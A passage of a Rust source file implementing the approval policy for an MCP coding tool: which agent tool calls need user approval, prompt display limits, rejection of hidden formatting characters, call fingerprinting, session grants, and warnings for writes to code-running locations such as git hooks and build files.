//! Policy that sits between an authenticated MCP call and the workspace host: rate limiting, approval of effectful
//! tools (answered by the user in the active window), grants, and a metadata-only audit trail. There is exactly one
//! implementation of this policy; the TypeScript side only displays prompts and executes what was approved.

use codemcp_protocol::{Category, ErrorCode, ExecutionEnvelope, ProtocolError};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use std::collections::{HashMap, VecDeque};
use std::sync::Mutex;
use std::time::{Duration, Instant};

/// Longest an "allow for session" grant lives (it also ends when the workspace generation changes).
pub const GRANT_TTL: Duration = Duration::from_secs(3600);

/// The most an approval prompt shows of one argument. The schemas in `tools.rs` and `browser_tools.rs` publish the same
/// numbers, so a client never learns a limit only from a refusal.
pub mod shown {
    /// Characters of a command line.
    pub const COMMAND: usize = 1500;
    /// Lines of a command.
    pub const COMMAND_LINES: usize = 30;
    /// Characters of a working directory.
    pub const CWD: usize = 512;
    /// Edits of one `edit_file` or `edit_lines` call.
    pub const EDITS: usize = 10;
    /// Characters of an edit's old text, its new text or an inserted line.
    pub const EDIT_TEXT: usize = 400;
    /// Characters of an expression evaluated in a debuggee.
    pub const EXPRESSION: usize = 1500;
    /// Characters typed into a page.
    pub const TYPED: usize = 300;
    /// Characters of the task of a subagent.
    pub const TASK: usize = 4000;
    /// Characters of an experiment's candidate patch.
    pub const PATCH: usize = 6000;
    /// Lines of a whole prompt. The editor refuses a longer one (`ui/approvals.ts` holds the same two numbers;
    /// `tests/fixtures/approval-limits.json` pins both sides).
    pub const PROMPT_LINES: usize = 24;
    /// UTF-16 units of one line of a prompt.
    pub const PROMPT_LINE_UNITS: usize = 32 * 1024;
    /// Lines the pipeline puts above a tool's own: the workspace folder and the cell or workflow that asked.
    pub const CONTEXT_LINES: usize = 2;
}

/// Whether a tool needs the user's approval before it runs. Cancelling one's own agent, browser, process or test run is
/// the only effectful kind that does not: it starts nothing and only stops work the user already approved.
pub fn needs_approval(category: Category, tool: &str) -> bool {
    !is_own_stop(tool)
        && !is_plan_tool_without_prompt(tool)
        && matches!(
            category,
            Category::Write | Category::Execute | Category::Network | Category::Control
        )
}

/// Work plan tools never open a prompt: they only touch the plan store, which is private to the extension and never the
/// project, and a person approves a plan itself in the Control Center. Deleting a plan is the exception and asks like
/// any other write.
pub fn is_plan_tool_without_prompt(tool: &str) -> bool {
    tool.starts_with("plan_") && tool != "plan_delete"
}

/// Stopping one's own agent, browser session, process, test or experiment: starts nothing, so it never asks and no
/// permission mode refuses it.
pub fn is_own_stop(tool: &str) -> bool {
    matches!(
        tool,
        "subagent_cancel"
            | "browser_close"
            | "browser_close_tab"
            | "process_cancel"
            | "test_cancel"
            | "experiment_cancel"
            | "execute_interrupt"
            | "execute_reset"
    )
}

/// SHA-256 of the canonical (sorted-key) JSON of everything an approval is bound to.
pub fn fingerprint(env: &ExecutionEnvelope) -> String {
    let canon = json!({
        "principal": env.caller_id,
        "tool": env.tool,
        "args": env.args,
        "workspace": env.workspace_identity,
        "generation": env.activation_generation,
        "operation": env.operation_id,
        "agent": env.agent_id,
        "attempt": env.attempt_generation,
        "executionWorkspace": env.execution_workspace_id,
        "sourceRevision": env.source_revision,
        "intent": env.intent,
        "idempotencyKey": env.idempotency_key,
        "parentOperation": env.parent_operation_id,
        "pathPolicy": env.path_policy,
        "roots": env.roots,
    });
    let bytes = serde_json::to_vec(&canon).unwrap_or_default();
    Sha256::digest(bytes)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// [`fingerprint`] of a call that is also bound to something outside the envelope: the route of a dynamic tool (server,
/// definition and schema digests, destination, connection and credential identity).
pub fn bound_fingerprint(env: &ExecutionEnvelope, route: &str) -> String {
    Sha256::digest(format!("{}\n{route}", fingerprint(env)).as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// SHA-256 of the canonical JSON of `args`, whole: what a decision is compared by.
pub(crate) fn args_digest(args: &Value) -> String {
    let bytes = serde_json::to_vec(args).unwrap_or_default();
    Sha256::digest(bytes)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

fn clip(s: &str, n: usize) -> String {
    if s.chars().count() <= n {
        s.to_owned()
    } else {
        format!("{}…", s.chars().take(n).collect::<String>())
    }
}

/// Characters that would make the prompt show something other than what runs: control characters (other than newline and
/// tab) and zero-width or bidirectional formatting characters.
fn suspicious(c: char) -> bool {
    (c.is_control() && c != '\n' && c != '\t')
        || matches!(c, '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{2064}' | '\u{2066}'..='\u{2069}' | '\u{FEFF}')
}

pub(crate) fn escape_display(s: &str) -> String {
    s.chars()
        .map(|c| {
            if suspicious(c) {
                format!("⟦U+{:04X}⟧", c as u32)
            } else {
                c.to_string()
            }
        })
        .collect()
}

/// Head and tail with an explicit note: for text whose omission cannot change what runs (memories, sandboxed prompts).
fn head_tail(s: &str, each: usize) -> String {
    let n = s.chars().count();
    if n <= each * 2 {
        return s.to_owned();
    }
    let head: String = s.chars().take(each).collect();
    let tail: String = s.chars().skip(n - each).collect();
    format!("{head} ⟦{} characters not shown⟧ {tail}", n - each * 2)
}

fn short_hash(s: &str) -> String {
    Sha256::digest(s.as_bytes())
        .iter()
        .take(6)
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// Locations where a write can make something run later (git hooks, editor tasks, build scripts, CI).
fn code_bearing_path(path: &str) -> bool {
    let p = path.replace('\\', "/").to_ascii_lowercase();
    let segs: Vec<&str> = p.split('/').filter(|x| !x.is_empty()).collect();
    const DIRS: [&str; 8] = [
        ".git",
        ".vscode",
        ".husky",
        ".github",
        ".cursor",
        ".claude",
        ".idea",
        ".devcontainer",
    ];
    const FILES: [&str; 9] = [
        "package.json",
        "makefile",
        ".envrc",
        "justfile",
        "build.rs",
        "setup.py",
        "tasks.json",
        "pyproject.toml",
        "dockerfile",
    ];
    // The last segment counts as a folder too: the call may move or delete the whole folder.
    segs.iter().any(|d| DIRS.contains(d)) || segs.last().is_some_and(|f| FILES.contains(f))
}

/// Whether a file tool touches a [`code_bearing_path`] with any of its paths. One rule for all of them, so a client gets
/// no weaker prompt by choosing another tool.
fn touches_code_location(tool: &str, args: &Value) -> bool {
    matches!(
        tool,
        "write_file" | "edit_file" | "edit_lines" | "delete_path" | "rename_path"
    ) && ["path", "from", "to"].iter().any(|k| {
        args.get(*k)
            .and_then(Value::as_str)
            .is_some_and(code_bearing_path)
    })
}

/// Where a memory goes; the store's default when the call names no scope.
fn memory_scope(args: &Value) -> &str {
    args.get("scope")
        .and_then(Value::as_str)
        .filter(|s| !s.is_empty())
        .unwrap_or("workspace")
}

/// Says where the task of a `subagent_start` goes, for the owner who decides about it.
pub trait SubagentReview {
    /// The owner's lines, `None` when no model can be named: the call is then refused, never shown with a guess.
    fn review_lines(&self, args: &Value) -> Option<Vec<String>>;
}

impl SubagentReview for crate::subagent::SubagentService {
    fn review_lines(&self, args: &Value) -> Option<Vec<String>> {
        self.review_lines(args)
    }
}

/// Refuses calls whose approval prompt could not show everything that matters. The prompt is the user's only view of
/// what "Allow" does, so a call that cannot be shown completely is not asked about at all.
pub fn review(tool: &str, args: &Value, subagents: &dyn SubagentReview) -> Result<(), String> {
    review_args(tool, args, subagents)?;
    // Whatever the arguments, what the prompt is made of must be something the editor takes.
    let lines = summary(tool, args, subagents);
    if lines.len() > shown::PROMPT_LINES - shown::CONTEXT_LINES
        || lines
            .iter()
            .any(|l| l.encode_utf16().count() > shown::PROMPT_LINE_UNITS)
    {
        return Err(
            "the call is too large to be shown completely in the approval prompt; split it into smaller steps"
                .to_owned(),
        );
    }
    Ok(())
}

fn review_args(tool: &str, args: &Value, subagents: &dyn SubagentReview) -> Result<(), String> {
    let s = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("");
    let fits = |what: &str, v: &str, max: usize| -> Result<(), String> {
        if v.chars().count() > max {
            return Err(format!(
                "{what} is longer than {max} characters and cannot be shown completely in the approval prompt; split it into smaller steps"
            ));
        }
        if v.chars().any(suspicious) {
            return Err(format!(
                "{what} contains control or bidirectional formatting characters that cannot be shown faithfully"
            ));
        }
        Ok(())
    };
    let few_lines = |command: &str| {
        if command.lines().count() > shown::COMMAND_LINES {
            return Err(format!(
                "the command has more than {} lines and cannot be shown completely in the approval prompt",
                shown::COMMAND_LINES
            ));
        }
        Ok(())
    };
    let few_edits = |n: usize| {
        if n > shown::EDITS {
            return Err(format!(
                "more than {} edits cannot be shown completely in the approval prompt; split them",
                shown::EDITS
            ));
        }
        Ok(())
    };
    match tool {
        "run_command" | "process_start" | "test_run" => {
            fits("the command", s("command"), shown::COMMAND)?;
            fits("the working directory", s("cwd"), shown::CWD)?;
            few_lines(s("command"))
        }
        "edit_file" => {
            let edits = args
                .get("edits")
                .and_then(Value::as_array)
                .map_or(0, Vec::len);
            few_edits(edits)?;
            for e in args
                .get("edits")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
            {
                fits(
                    "an edit's old text",
                    e.get("oldText").and_then(Value::as_str).unwrap_or(""),
                    shown::EDIT_TEXT,
                )?;
                fits(
                    "an edit's new text",
                    e.get("newText").and_then(Value::as_str).unwrap_or(""),
                    shown::EDIT_TEXT,
                )?;
            }
            fits("the path", s("path"), 4096)
        }
        "edit_lines" => {
            let edits = args
                .get("edits")
                .and_then(Value::as_array)
                .cloned()
                .unwrap_or_default();
            few_edits(edits.len())?;
            for e in &edits {
                for l in e
                    .get("lines")
                    .and_then(Value::as_array)
                    .into_iter()
                    .flatten()
                {
                    fits(
                        "an inserted line",
                        l.as_str().unwrap_or(""),
                        shown::EDIT_TEXT,
                    )?;
                }
            }
            fits("the path", s("path"), 4096)
        }
        "edit_apply" => fits("the proposal id", s("proposalId"), 128),
        "debug_launch" => {
            let shown = match args.get("configuration") {
                Some(Value::String(name)) => name.clone(),
                Some(other) => other.to_string(),
                None => String::new(),
            };
            fits("the debug configuration", &shown, 1500)
        }
        "ast_grammar_install" => fits("the language", s("language"), 32),
        "git_commit_apply" => fits("the plan id", s("planId"), 128),
        "debug_evaluate" => fits("the expression", s("expression"), shown::EXPRESSION),
        "execute" => review_eval(args),
        "debug_breakpoint_add" => {
            fits("the path", s("path"), 4096)?;
            fits("the condition", s("condition"), 500)?;
            fits("the log message", s("logMessage"), 500)
        }
        "write_file" | "delete_path" => fits("the path", s("path"), 4096),
        "rename_path" => {
            fits("the source path", s("from"), 4096)?;
            fits("the destination path", s("to"), 4096)
        }
        "browser_type" => fits("the text", s("text"), shown::TYPED),
        "browser_open" => fits("the URL", s("url"), 2048),
        "experiment_prepare" => {
            fits("the command", s("command"), shown::COMMAND)?;
            fits("the name", s("name"), 60)?;
            few_lines(s("command"))
        }
        "experiment_run" => fits("the patch", s("patch"), shown::PATCH),
        "subagent_start" => {
            // It works without a person at the keyboard: its whole task and where it goes are shown to the owner, so a
            // task that cannot be routed or does not fit is refused.
            if subagents.review_lines(args).is_none() {
                return Err(
                    "no model can take this task, so it cannot be shown for approval".to_owned(),
                );
            }
            // The restrictions are shown in full; a policy that cannot be parsed or shown completely is refused.
            if let Some(p) =
                crate::subagent::authority::parse_policy(args).map_err(|e| e.message)?
            {
                fits("the policy", &p.summary(), 3000)?;
            }
            fits("the title", s("title"), 80)?;
            if s("title").chars().any(char::is_control) {
                return Err("the title must be one line of plain text".to_owned());
            }
            fits("the task", s("task"), shown::TASK)
        }
        t if t.starts_with("browser_") => crate::browser_tools::review(t, args),
        _ => Ok(()),
    }
}

/// Combinations of `execute` arguments the schema cannot express: a throw-away kernel has no session to name or reset, and the
/// foreground wait only means something for a background cell.
pub fn eval_args_problem(args: &Value) -> Option<&'static str> {
    if args.get("foregroundMs").is_some()
        && args.get("background").and_then(Value::as_bool) != Some(true)
    {
        return Some("foregroundMs only applies with background=true");
    }
    if args.get("persistent").and_then(Value::as_bool) != Some(false) {
        return None;
    }
    if args.get("sessionId").is_some() {
        return Some(
            "sessionId cannot be combined with persistent=false: a throw-away kernel has no session",
        );
    }
    if args.get("reset").and_then(Value::as_bool) == Some(true) {
        return Some(
            "reset cannot be combined with persistent=false: a throw-away kernel always starts fresh",
        );
    }
    None
}

/// The approval of a code cell shows all of it (see `approval_preview`), so a cell that cannot be shown completely, or that
/// hides characters that would make the shown text differ from the text that runs, is refused instead of asked about.
fn review_eval(args: &Value) -> Result<(), String> {
    let s = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("");
    if !matches!(s("language"), "py" | "js" | "ts") {
        return Err("language must be py, js or ts".to_owned());
    }
    let code = s("code");
    if code.is_empty() {
        return Err("the code is empty".to_owned());
    }
    if code.len() > MAX_PREVIEW_BYTES {
        return Err(format!(
            "the code is larger than {} KiB and cannot be shown completely in the approval prompt; split it into smaller cells",
            MAX_PREVIEW_BYTES / 1024
        ));
    }
    // A carriage return is shown faithfully by the preview editor; every other control, zero-width and bidirectional
    // formatting character could make the shown text differ from what runs.
    if code.chars().any(|c| c != '\r' && suspicious(c)) {
        return Err("the code contains control or bidirectional formatting characters that cannot be shown faithfully".to_owned());
    }
    if s("title").chars().count() > 120 || s("title").chars().any(suspicious) {
        return Err("the title is too long or contains control characters".to_owned());
    }
    eval_args_problem(args).map_or(Ok(()), |m| Err(m.to_owned()))
}

/// Prompt lines of an `execute` call: what kind of code, the trust statement, how the kernel is used and the code itself.
fn eval_summary(args: &Value) -> Vec<String> {
    let s = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("");
    let root = args.get("root").and_then(Value::as_u64).unwrap_or(0);
    let (lang, runtime) = match s("language") {
        "py" => ("Python", "python"),
        "js" => ("JavaScript", "bun"),
        "ts" => ("TypeScript", "bun"),
        other => (other, "unknown"),
    };
    let code = s("code");
    let shown = if code.chars().count() <= 4000 {
        code.to_owned()
    } else {
        format!(
            "{} ⟦the remaining {} characters are in the full preview⟧",
            clip(code, 1500),
            code.chars().count().saturating_sub(1500)
        )
    };
    let kernel = if args.get("persistent").and_then(Value::as_bool) == Some(false) {
        "a throw-away kernel (nothing is kept)".to_owned()
    } else {
        format!(
            "session {}{}",
            if s("sessionId").is_empty() {
                "default"
            } else {
                s("sessionId")
            },
            if args.get("reset").and_then(Value::as_bool) == Some(true) {
                ", restarted with fresh globals first"
            } else {
                " (globals persist between cells)"
            }
        )
    };
    let mut lines = vec![
        format!("Run {lang} code on the {runtime} runtime in {kernel}"),
        "ARBITRARY CODE, NOT A SANDBOX: it runs with your user's rights and can read and write your files, start programs and use the network. Review the code below; the whole cell is in the preview.".to_owned(),
        format!("Workspace root index: {root}"),
        format!(
            "Timeout: {} ms",
            args.get("timeoutMs").and_then(Value::as_u64).unwrap_or(120_000)
        ),
    ];
    if args.get("background").and_then(Value::as_bool) == Some(true) {
        lines.push(format!(
            "BACKGROUND: after {} ms the call returns and this code KEEPS RUNNING in the background (visible and stoppable in Operations) until it ends or its timeout passes. It cannot call CodeMCP tools once it is in the background.",
            args.get("foregroundMs").and_then(Value::as_u64).unwrap_or(5000)
        ));
    }
    lines.push(format!(
        "Code ({} bytes, sha256 {}…):\n{shown}",
        code.len(),
        short_hash(code)
    ));
    lines
}

/// The stored object an approval is about, so the editor can show it (host-side proposals and plans are invisible to the gateway).
pub fn approval_subject(tool: &str, args: &Value) -> Option<Value> {
    let id = |k: &str, kind: &str| {
        args.get(k)
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty() && s.len() <= 128)
            .map(|s| json!({"kind": kind, "id": s}))
    };
    match tool {
        "edit_apply" => id("proposalId", "proposal"),
        "git_commit_apply" => id("planId", "plan"),
        _ => None,
    }
}

/// The largest exact subject (command, file content, code) sent with an approval; a bigger one is announced as incomplete so
/// that the editor refuses it instead of approving a summary.
pub const MAX_PREVIEW_BYTES: usize = 256 * 1024;

/// The exact thing an approved call would run or write, for the editor's read-only preview. It is taken from the validated
/// arguments (never from the shortened summary), carries the SHA-256 of that text so the editor can verify what it was given,
/// and says `complete: false` (without the text) when the subject is too big to be sent whole. `None` for tools whose
/// arguments carry nothing executable to show. Interpreters and shells are not named here: the editor asks the workspace host
/// which shell it really runs, and a code cell names its runtime from its own `language`.
pub fn approval_preview(tool: &str, args: &Value) -> Option<Value> {
    let s = |k: &str| args.get(k).and_then(Value::as_str);
    let root = args.get("root").and_then(Value::as_u64).unwrap_or(0);
    let mut meta = serde_json::Map::new();
    let (kind, text): (&str, String) = match tool {
        "run_command" | "process_start" | "test_run" => {
            meta.insert("cwd".to_owned(), json!(s("cwd").unwrap_or("")));
            if runs_where_session_is(args) {
                meta.insert("inSession".to_owned(), json!(true));
            }
            meta.insert("root".to_owned(), json!(root));
            meta.insert("shell".to_owned(), json!(shell_label(args)));
            ("command", s("command")?.to_owned())
        }
        // It runs in a copy of the folder, so there is no directory of the workspace to name.
        "experiment_prepare" => {
            meta.insert("isolated".to_owned(), json!(true));
            meta.insert("root".to_owned(), json!(root));
            meta.insert("shell".to_owned(), json!(shell_label(args)));
            ("command", s("command")?.to_owned())
        }
        "write_file" => {
            meta.insert("path".to_owned(), json!(s("path")?));
            meta.insert("root".to_owned(), json!(root));
            meta.insert(
                "overwrite".to_owned(),
                json!(args.get("overwrite").and_then(Value::as_bool) == Some(true)),
            );
            ("file", s("content")?.to_owned())
        }
        "edit_file" | "edit_lines" => {
            meta.insert("path".to_owned(), json!(s("path")?));
            meta.insert("root".to_owned(), json!(root));
            let body = json!({"path": s("path")?, "edits": args.get("edits")?});
            ("json", serde_json::to_string_pretty(&body).ok()?)
        }
        "experiment_run" => ("patch", s("patch").filter(|p| !p.is_empty())?.to_owned()),
        // The runtime follows from the language the call names: Python for `py`, Bun for `js` and `ts`.
        "execute" => {
            let language = s("language")?;
            let runtime = match language {
                "py" => "python",
                "js" | "ts" => "bun",
                _ => return None,
            };
            meta.insert("language".to_owned(), json!(language));
            meta.insert("runtime".to_owned(), json!(runtime));
            ("code", s("code")?.to_owned())
        }
        _ => return None,
    };
    let digest: String = Sha256::digest(text.as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();
    let complete = text.len() <= MAX_PREVIEW_BYTES;
    meta.insert("kind".to_owned(), json!(kind));
    meta.insert("bytes".to_owned(), json!(text.len()));
    meta.insert("sha256".to_owned(), json!(digest));
    meta.insert("complete".to_owned(), json!(complete));
    if complete {
        meta.insert("text".to_owned(), json!(text));
    }
    Some(Value::Object(meta))
}

/// What a session grant for this call would cover, in words for the prompt; `None` = only "allow once" is offered.
pub fn grant_label(tool: &str, args: &Value) -> Option<&'static str> {
    match tool {
        // A grant is bound to a name; a dynamic tool's definition can change under it, so each call is asked about.
        t if codemcp_mcp::is_dynamic_name(t) => None,
        "run_command" | "process_start" | "test_run" => {
            Some("Allow this exact command for the session")
        }
        // The exact code is what runs, so only the identical cell is covered; the grant is for this tool alone and never
        // for anything the code might ask other tools to do.
        "execute" => Some("Allow this exact code for the session"),
        // A proposal's files are known only to the workspace host, so every apply is asked about on its own.
        "edit_apply" | "git_commit_apply" => None,
        // Running code in the debuggee or starting a program is asked about every time.
        "debug_launch" | "debug_evaluate" | "debug_adopt" => None,
        // Both hold expressions the debuggee evaluates each time the line is reached.
        "debug_breakpoint_add"
            if ["condition", "logMessage"]
                .iter()
                .any(|k| args.get(*k).is_some()) =>
        {
            None
        }
        "debug_control" => Some("Allow stepping and continuing this debug session"),
        "debug_breakpoint_add" | "debug_breakpoint_remove" => {
            Some("Allow breakpoint changes for the session")
        }
        t if touches_code_location(t, args) => None,
        "delete_path" if args.get("recursive").and_then(Value::as_bool) == Some(true) => {
            Some("Allow deleting this path and everything in it for the session")
        }
        "write_file" | "edit_file" | "edit_lines" | "delete_path" => {
            Some("Allow changes to this path for the session")
        }
        "rename_path" => Some("Allow this rename for the session"),
        "subagent_start" | "experiment_prepare" | "experiment_run" => None,
        // Each names one stored thing that is gone afterwards: a grant could only cover others.
        "memory_delete" | "plan_delete" => None,
        "memory_save" | "learn" => Some(match memory_scope(args) {
            "user" => "Allow such notes for every project for the session",
            "session" => "Allow such notes for this conversation for the session",
            _ => "Allow such notes for this workspace for the session",
        }),
        "memory_update" => Some("Allow changes to this memory for the session"),
        // A persisted profile, a mode override or main-world access is never covered by a grant for a plain site visit.
        "browser_open"
            if ["profileId", "headless", "mainWorld"]
                .iter()
                .any(|k| args.get(*k).is_some()) =>
        {
            None
        }
        "browser_click" => Some("Allow clicks in this browser session"),
        "browser_type" => None,
        t if t.starts_with("browser_") => crate::browser_tools::grant_label(t, args),
        _ => Some("Allow for this session"),
    }
}

/// The arguments a session grant is bound to, so a grant for one thing never covers a different one.
fn grant_scope(tool: &str, args: &Value) -> String {
    let g = |k: &str| args.get(k).cloned().unwrap_or(Value::Null);
    match tool {
        "run_command" | "process_start" | "test_run" | "browser_type" | "execute" => {
            args_digest(args)
        }
        "debug_control" => args_digest(&json!([g("sessionId")])),
        "write_file" | "edit_file" | "edit_lines" => args_digest(&json!([g("path"), g("root")])),
        // Removing one file and removing a whole tree are different decisions.
        "delete_path" => args_digest(&json!([
            g("path"),
            g("root"),
            g("recursive").as_bool() == Some(true)
        ])),
        "rename_path" => args_digest(&json!([g("from"), g("to"), g("root")])),
        // A note for one workspace is a smaller decision than one that every project reads.
        "memory_save" => args_digest(&json!([memory_scope(args), g("session"), g("kind")])),
        "learn" => args_digest(&json!([memory_scope(args)])),
        "memory_update" => args_digest(&json!([g("id")])),
        "browser_click" => args_digest(&json!([g("sessionId")])),
        "browser_open" | "browser_navigate" | "browser_new_tab" => {
            let url = args
                .get("url")
                .and_then(Value::as_str)
                .map(str::to_owned)
                .or_else(|| {
                    crate::browser_tools::expand_macro(
                        args.get("macro").and_then(Value::as_str)?,
                        args.get("query").and_then(Value::as_str).unwrap_or(""),
                    )
                })
                .unwrap_or_default()
                .to_ascii_lowercase();
            let origin: String = url.split("://").nth(1).map_or(String::new(), |r| {
                format!(
                    "{}://{}",
                    url.split("://").next().unwrap_or(""),
                    r.split(['/', '?', '#']).next().unwrap_or("")
                )
            });
            if tool == "browser_open" {
                return args_digest(&json!([
                    origin,
                    g("profileId"),
                    g("headless"),
                    g("mainWorld")
                ]));
            }
            args_digest(&json!(origin))
        }
        t if t.starts_with("browser_") => args_digest(&json!([g("sessionId")])),
        _ => String::from("*"),
    }
}

/// Human-readable facts shown in the approval prompt, built from the validated arguments (never from free text the
/// caller controls beyond the arguments themselves).
pub fn summary(tool: &str, args: &Value, subagents: &dyn SubagentReview) -> Vec<String> {
    let mut lines = summary_raw(tool, args, subagents);
    if touches_code_location(tool, args) {
        // Right below the path and the folder, above the edits or the content.
        let at = lines
            .iter()
            .position(|l| l.starts_with("Workspace root index"))
            .map_or(lines.len(), |i| i + 1);
        lines.insert(at, "WARNING: this location can make code run later (git hooks, editor tasks, build scripts, CI).".to_owned());
    }
    lines.iter().map(|l| escape_display(l)).collect()
}

/// The engine a command runs on, as the approval prompt names it. `auto` is resolved here, before approval, so the
/// decision binds the rule: the bundled bash engine, and only if the host has none the platform shell.
fn shell_label(args: &Value) -> &'static str {
    match args.get("shell").and_then(Value::as_str) {
        Some("embedded") => "embedded bash engine (bundled; not a sandbox)",
        Some("native") => "platform shell",
        _ => {
            "embedded bash engine (bundled; not a sandbox); only if the host has none: PowerShell 7, Windows PowerShell, cmd.exe (Windows) or /bin/sh"
        }
    }
}

/// Whether the command runs wherever its persistent session is: it continues one and names no directory.
fn runs_where_session_is(args: &Value) -> bool {
    let text = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("");
    !text("session").is_empty()
        && text("cwd").is_empty()
        && args.get("resetSession").and_then(Value::as_bool) != Some(true)
}

/// The persistent-session line of the approval prompt, only for a call that names a session.
fn session_line(args: &Value) -> Option<String> {
    let name = args.get("session").and_then(Value::as_str)?;
    let reset = args.get("resetSession").and_then(Value::as_bool) == Some(true);
    Some(if reset {
        format!("Session: {name} (restarted; state then persists between calls)")
    } else {
        format!("Session: {name} (state persists between calls)")
    })
}

/// The tags of a memory, only for a call that names some.
fn tags_line(args: &Value) -> Option<String> {
    let tags: Vec<&str> = args
        .get("tags")?
        .as_array()?
        .iter()
        .filter_map(Value::as_str)
        .collect();
    (!tags.is_empty()).then(|| format!("Tags: {}", tags.join(", ")))
}

fn summary_raw(tool: &str, args: &Value, subagents: &dyn SubagentReview) -> Vec<String> {
    let s = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("");
    let root = args.get("root").and_then(Value::as_u64).unwrap_or(0);
    match tool {
        "run_command" | "process_start" | "test_run" => {
            let mut lines = vec![
            format!(
                "{}: {}",
                match tool {
                    "process_start" => "Command (runs in the background)",
                    "test_run" => "Test command",
                    _ => "Command",
                },
                s("command")
            ),
            format!(
                "Directory: {}",
                if runs_where_session_is(args) {
                    "(the session's current directory; the workspace root when this call starts the session)"
                } else if s("cwd").is_empty() {
                    "(workspace root)"
                } else {
                    s("cwd")
                }
            ),
            format!("Workspace root index: {root}"),
            format!(
                "Timeout: {} ms",
                args.get("timeoutMs")
                    .and_then(Value::as_u64)
                    .unwrap_or(120_000)
            ),
            format!("Shell: {}", shell_label(args)),
            ];
            lines.extend(session_line(args));
            lines
        }
        "edit_file" => {
            let edits = args
                .get("edits")
                .and_then(Value::as_array)
                .cloned()
                .unwrap_or_default();
            let mut v = vec![
                format!("File: {}", s("path")),
                format!("Workspace root index: {root}"),
                format!("{} edit(s)", edits.len()),
            ];
            for e in &edits {
                let o = e.get("oldText").and_then(Value::as_str).unwrap_or("");
                let n = e.get("newText").and_then(Value::as_str).unwrap_or("");
                v.push(format!(
                    "- replace “{}” with “{}”",
                    clip(o, 400),
                    clip(n, 400)
                ));
            }
            v
        }
        "edit_lines" => {
            let edits = args
                .get("edits")
                .and_then(Value::as_array)
                .cloned()
                .unwrap_or_default();
            let mut v = vec![
                format!("File: {}", s("path")),
                format!("Workspace root index: {root}"),
                format!("{} anchored edit(s)", edits.len()),
            ];
            let line_of = |a: Option<&Value>| {
                a.and_then(Value::as_str)
                    .and_then(|a| a.split('#').next())
                    .unwrap_or("?")
                    .to_owned()
            };
            for e in &edits {
                let lines: Vec<&str> = e
                    .get("lines")
                    .and_then(Value::as_array)
                    .into_iter()
                    .flatten()
                    .filter_map(Value::as_str)
                    .collect();
                let body = clip(&lines.join("\n"), 400);
                v.push(match e.get("op").and_then(Value::as_str).unwrap_or("") {
                    "replace" => {
                        let start = line_of(e.get("start"));
                        let end = e.get("end").map_or_else(|| start.clone(), |x| line_of(Some(x)));
                        if lines.is_empty() {
                            format!("- delete lines {start}-{end}")
                        } else {
                            format!("- replace lines {start}-{end} with “{body}”")
                        }
                    }
                    "insertBefore" => format!("- insert before line {}: “{body}”", line_of(e.get("at"))),
                    "insertAfter" => format!("- insert after line {}: “{body}”", line_of(e.get("at"))),
                    other => format!("- unknown operation {}", clip(other, 40)),
                });
            }
            v
        }
        "debug_launch" => vec![
            match args.get("configuration") {
                Some(Value::String(name)) => format!("Start the debug configuration “{name}” from launch.json"),
                Some(other) => format!("Start a debug session with this configuration: {other}"),
                None => "Start a debug session".to_owned(),
            },
            format!("Workspace root index: {root}"),
            "A debug session runs the program with the debugger attached.".to_owned(),
        ],
        "execute" => eval_summary(args),
        "debug_adopt" => vec![
            format!("Let this client control the debug session {} that you started", s("sessionId")),
            "It can then step, continue, inspect variables and stop the session.".to_owned(),
        ],
        "debug_control" => vec![format!("Debug session {}: {}", s("sessionId"), s("action"))],
        "debug_evaluate" => vec![
            format!("Evaluate in debug session {}: {}", s("sessionId"), s("expression")),
            "The expression runs inside the program being debugged and can change its state.".to_owned(),
        ],
        "debug_breakpoint_add" => {
            let mut lines = vec![
                format!("Set a breakpoint at {}:{}", s("path"), args.get("line").and_then(Value::as_u64).unwrap_or(0)),
                format!("Workspace root index: {root}"),
            ];
            if args.get("condition").is_some() {
                lines.push(format!("Condition, evaluated inside the program being debugged: {}", s("condition")));
            }
            if args.get("logMessage").is_some() {
                lines.push(format!("Log message, whose {{expressions}} are evaluated inside the program being debugged: {}", s("logMessage")));
            }
            lines
        }
        "debug_breakpoint_remove" => vec![format!(
            "Remove {} breakpoint(s) this client added",
            args.get("ids").and_then(Value::as_array).map_or(0, Vec::len)
        )],
        "git_commit_apply" => vec![
            format!("Create the commits of plan {} (digest {})", s("planId"), if s("planDigest").is_empty() { "not given" } else { s("planDigest") }),
            "Each commit is built apart from your staged changes, which stay as they are; your repository hooks run.".to_owned(),
            "The commit messages and files are in the plan: review them in the CodeMCP view before allowing. Nothing is pushed.".to_owned(),
        ],
        "ast_grammar_install" => vec![
            format!("Download the {} grammar (a WebAssembly module)", s("language")),
            "From the pinned stencil-hq/wasm-grammars release; the module is verified against its pinned SHA-256 before it is used.".to_owned(),
            "No project data is sent.".to_owned(),
        ],
        "edit_apply" => vec![
            format!("Apply the previewed edit proposal {}", s("proposalId")),
            "The files and changes are in the proposal; review them in the CodeMCP view before allowing.".to_owned(),
            "The proposal is refused if any file changed since it was previewed.".to_owned(),
        ],
        "write_file" => vec![
                format!("File: {}", s("path")),
                format!("Workspace root index: {root}"),
                format!(
                    "{} bytes{} (sha256 {}…)",
                    s("content").len(),
                    if args.get("overwrite").and_then(Value::as_bool) == Some(true) {
                        ", replaces an existing file"
                    } else {
                        ", new file"
                    },
                    short_hash(s("content"))
                ),
                format!("Content: {}", head_tail(s("content"), 400)),
            ],
        "delete_path" => vec![
            format!("Delete: {}", s("path")),
            format!("Workspace root index: {root}"),
            format!(
                "Recursive: {}",
                args.get("recursive").and_then(Value::as_bool) == Some(true)
            ),
        ],
        "learn" => {
            let mut v = vec![
                format!("Learn: {}", head_tail(s("memory"), 700)),
                format!("Scope: {}", memory_scope(args)),
            ];
            if !s("context").is_empty() {
                v.push(format!("Context: {}", head_tail(s("context"), 750)));
            }
            v.extend(tags_line(args));
